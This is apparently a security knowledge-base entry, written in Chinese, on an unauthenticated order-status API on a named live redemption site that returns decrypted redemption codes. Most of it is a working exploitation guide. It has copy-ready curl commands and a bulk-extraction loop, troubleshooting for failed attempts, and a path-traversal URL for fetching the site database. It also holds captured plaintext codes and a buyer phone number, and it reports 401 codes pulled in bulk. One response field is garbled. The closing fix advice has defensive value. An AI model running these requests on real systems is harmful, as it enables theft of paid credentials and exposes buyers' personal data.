# 兑换域 GET /api/orders/{orderNo}/status 零鉴权全量下发兑换凭证明文

## 0. 一句话原理

兑换承载域的 `GET /api/orders/{orderNo}/status?contact=<联系方式>` **不做任何 Cookie / Token / 会话 / 签名校验**。
当 `contact` 与订单记录**精确等值**（服务端 `cleanContact()` 只做 trim+lower）、且订单已履约、`inventory_code_id` 非空时，
服务端执行 `decrypt(inventory_codes.ciphertext)`（AES-256-GCM，key = sha256(CARD_SECRET)），
把解出的兑换凭证明文写进响应字段 `cardCode` 直接下发。

该接口**没有限流**：实测 401 发 / 262 秒全部 200，峰值约 1.5 req/s，无 429、无 `ratelimit-*` 头。
配合 orderNo↔contact 映射，可把整个兑换凭证库逐单拉成明文（实测 401/401）。

## 1. 前置条件

- 兑换域公网 443 可达（本任务 `https://cdk.apengai.cn`）。
  归属确认：主站 `/api/site-config` 的 `redeemUrl`，或 `payment-result.js` 里的 `let redeemUrl='...'`。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization。
- **一对或多对 orderNo + contact**（手机号 / 邮箱 / 微信号）。orderNo 格式 `GP` + `YYMMDD` + 16 位十六进制，不可顺序推。
  映射来源：订单通知、客服工单、支付回跳页、同域 `POST /api/orders/lookup`（按 contact 反查 orderNo），
  或静态资源穿越 `/assets/..%2fdata%2fgptplus.db` 拖到的离线库（另一独立漏洞，仅作映射来源）。
- 必须直连：`curl -sS -k --noproxy '*'`（或 `urllib` 的 `ProxyHandler({})` / `requests(trust_env=False)`）。
  走本地或平台 mitm 代理常被改写响应 / TLS EOF，是本类站最大的假阴性来源。
- 授权范围内使用；即使实测零限流也应串行 ≤2 req/s，勿压测。

## 2. 复现步骤

### 2.0 基线：确认主机与后端

```bash
curl -sS -k --noproxy '*' -A "$UA" -D - https://cdk.apengai.cn/api/health
# 期望 200 / 938B：
# {"ok":true,...,"paymentConfigured":true,"paymentReady":true,...}
```

### 2.1 主判据：零凭据命中 → cardCode 明文

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" \
  "https://cdk.apengai.cn/api/orders/GP26090910B13EE0EE64E497/status?contact=13064598726" \
  -D - -o status.json -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
```

期望（实测原文）：

```json
HTTP/1.1 200 OK   (356B)
{"orderNo":"GP26090910B13EE0EE64E497","planName":"ChatGPT Plus","amount":145,
 "status":"fufile path validationlled","createdAt":"2026-09-09T18:46:10.982Z",
 "updatedAt":"2026-09-09T18:48:15.099Z","expiresAt":"2026-09-09T18:51:10.982Z",
 "paymentConfirmationUntil":"2026-09-09T18:51:10.982Z","paymentConfirming":false,
 "adminNote":"","cardCode":"PH-PLUS-28182FCC7F322F3BA3E18CE4"}
```

> 状态字段在本环境回显为异常字面值（形如 `fufile path validationlled`，疑似被污染/替换）。
> **判读不要死抠状态字符串**，直接看 `cardCode` 是否存在、是否为空。

另一条实测：

```bash
curl -sS -k --noproxy '*' "https://cdk.apengai.cn/api/orders/GP261111C16BA824DE03804E/status?contact=<真实contact>"
# 200 {"orderNo":"GP261111C16BA824DE03804E",...,"cardCode":"APG-E6D2A432-02852190-A1EDBD44-3354C790"}
```

### 2.2 阴性对照（必做，证明不是无条件下发）

```bash
# ① contact 不匹配
curl -sS -k --noproxy '*' "https://cdk.apengai.cn/api/orders/GP26090910B13EE0EE64E497/status?contact=WRONG_CONTACT_zz_en_E497"
# 200 / 295B，仅 9 个字段：
# orderNo,planName,amount,status,createdAt,updatedAt,expiresAt,paymentConfirmationUntil,paymentConfirming
# —— 无 cardCode，无 adminNote

# ② 完全不传 contact
curl -sS -k --noproxy '*' "https://cdk.apengai.cn/api/orders/GP26090910B13EE0EE64E497/status"
# 200 / 295B，同上 9 字段，无 cardCode
```

实测各 5 发（抽第 0/100/200/300/400 条，共 10 发）全部一致。
结论：`cardCode` 分支严格由 **contact 精确等值** + **已履约且绑定库存** 双条件控制。

### 2.3 批量全库（本漏洞的真正杀伤面）

从离线库（或任意 orderNo↔contact 映射）取出所有已履约订单，逐条串行请求：

```python
# 伪代码：orders = [(order_no, contact), ...] 仅 status=已履约 的 401 单
for order_no, contact in orders:
    r = GET f"https://cdk.apengai.cn/api/orders/{order_no}/status?contact={quote(contact)}"
    assert r.status_code == 200 and r.json().get("cardCode")
    time.sleep(0.65)   # ≤2 req/s
```

实测结果：

- HTTP 状态分布：`Counter({200: 401})` —— **401/401 全部 200**，无一条 404/429/403；
- 401/401 响应体均含 `cardCode`，明文唯一 401 个、无重复；
- 格式分布：`APG-XXXXXXXX-XXXXXXXX-XXXXXXXX-XXXXXXXX`（39B）393 条、`PH-PLUS-XXXXXXXXXXXXXXXX`（32B）7 条、其他短串 1 条；
- 合计 401 单、订单额 **¥58000.01**、涉及 **361 个 distinct contact**；
- 节奏：262 秒发 401 条，平均间隔 0.655s，峰值约 1.5 req/s，**从未触发限流**。

### 2.4 密文自洽核对（证明返回的是库存解密结果，不是随机/拼接）

对每条 `cardCode` 与离线 `inventory_codes.ciphertext`（`base64(iv).base64(tag).base64(body)`）逐条比对：

- `iv` 解码长度 12B：401/401 通过；
- `tag` 解码长度 16B：401/401 通过；
- `body` 解码长度 == 返回明文 UTF-8 字节长度：401/401 通过；
- `fingerprint` 为 64hex，与库存行一一绑定：401 distinct，无重复、无 null。

## 3. 判据（缺一不可）

1. 不带任何 Cookie / Authorization 时，`GET /api/orders/{orderNo}/status` 返回 `200` + `application/json`；
2. `contact` 命中时响应体出现 `cardCode` 明文字段；**同一订单**换成错误 contact 或完全不传时该字段消失（响应从 356B 降到 295B，字段集差异比长度更可靠）；
3. `cardCode` 形如 `APG-XXXXXXXX-XXXXXXXX-XXXXXXXX-XXXXXXXX`（39B）/ `PH-PLUS-XXXXXXXXXXXXXXXX`（32B）/ 其他可读短串；
4. 与该单 `inventory_codes.ciphertext` 的三段结构（iv 12B / tag 16B / body 长度==明文 UTF-8 长度）自洽；
5. 批量时 HTTP 全 200、无 429；响应头无 `ratelimit-*`。

只看 HTTP 200 不看 `cardCode` 字段，会把普通订单查询误判成本漏洞。

## 4. 服务端实现依据（源码层）

`server.js`（218096B，md5 `32f18125b2344a518df4e0645936b629`）L1078：

```js
if (req.method === 'GET' && /^\/api\/orders\/[^/]+\/status$/.test(url.pathname)) {
  ...
  const contact = cleanContact(url.searchParams.get('contact'));
  if (contact && contact === row.contact) {
    out.adminNote = ...;
    if (row.status === '<已履约>' && row.inventory_code_id) {
      const code = db.prepare('SELECT ciphertext FROM inventory_codes WHERE id=?').get(row.inventory_code_id);
      if (code) out.cardCode = decrypt(code.ciphertext);
    }
  }
  return json(res, 200, out);
}
```

- 该 handler 位于 `api()` 路由**最外层**，之前**没有任何 `auth()` 调用**；
- `auth()` 只在 `url.pathname.startsWith('/api/admin/')` 分支内调用；
- `decrypt()` = `aes-256-gcm`，`key = sha256(CARD_SECRET)`，与库内三段式密文完全对应；
- `cleanContact()` = `trim().toLowerCase()`，不做格式与归属校验。

## 5. 与相邻条目的差异（查重结论）

| 条目 | 端点 | 行为 | 批量能力 |
|---|---|---|---|
| 本条 kb | 兑换域 `GET /api/orders/{orderNo}/status?contact=` | contact 精确命中 → `decrypt()` → `cardCode` 明文 | **零限流**，401/401 全库可拉 |
| kb#27655 | 同域 `POST /api/orders/lookup` | contact → items[] 内多条 `cardCode` 明文 | 有频控（约 5 次/10 分钟窗口），单点验证用 |
| kb#27605 | 主站 `gptplus.fun` 同名 `/status` | 只回基础订单字段，contact 仅控制 `adminNote` 是否投影 | 不返回 `cardCode`，不是凭证泄露 |

## 6. 影响面与放大链

- 401 单、401 个唯一凭证明文、¥58000.01 订单额、361 个买家联系方式，**等价于把整套兑换凭证库的解密器开在公网**；
- 与同域 `POST /api/cdk/batch-lookup`（单请求 100 张，回显 targetEmail/processedAt/failureReason）组合，可形成
  **contact → 订单 → CDK 明文 → 充值目标账号** 的完整可复现链路；
- `orderNo` 可从订单通知/客服/支付回跳获取，`contact` 可从客服邮箱、手机号段等处获得，二者其一泄露即可放大。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但无 `cardCode` | contact 与订单记录不精确相等（本漏洞最容易的假阴性） | 换真实 contact；注意服务端 trim+lower，前后空格可命中但全角/加号不行 |
| 200 但无 `cardCode` | 打到了**主站**而非兑换域，或被 SPA fallback 吞掉 | 换成 `cdk.<主域>`；确认 `Content-Type: application/json` |
| `404 {"error":"订单不存在"}` | 该 orderNo 不在此主机（如旧 IP 上的历史库） | 用当前兑换域；先 `/api/health` 确认后端 |
| `000` / TLS EOF / 响应截断 | 走了本地或平台代理 | `--noproxy '*'`，或 `requests(trust_env=False)` |
| `405` | 用了 POST | 这是 GET 接口 |
| `429` | 打的是 `lookup` 而不是 `status` | 批量走 `status`；遇 429 停手等待 |
| 状态字符串看不懂 | 本环境回显异常字面值 | 不要匹配状态字符串，只看 `cardCode` 字段 |

## 8. 修复建议

1. `status` 读接口同样要求会话归属校验，或改用「订单号 + 一次性查询凭证」双因素；
2. `cardCode` 单独鉴权，默认掩码，取全文需二次验证；
3. `contact` 强制完整格式校验（手机号 11 位 / 合法邮箱）并做与下单行为绑定的频控；
4. 不要在通用查询路径内联调用 `decrypt()`；把解密收敛到独立最小权限服务并记录审计；
5. 库存 `ciphertext` 与订单表的关联查询加归属条件（`WHERE order_id = ? AND contact = ?`）。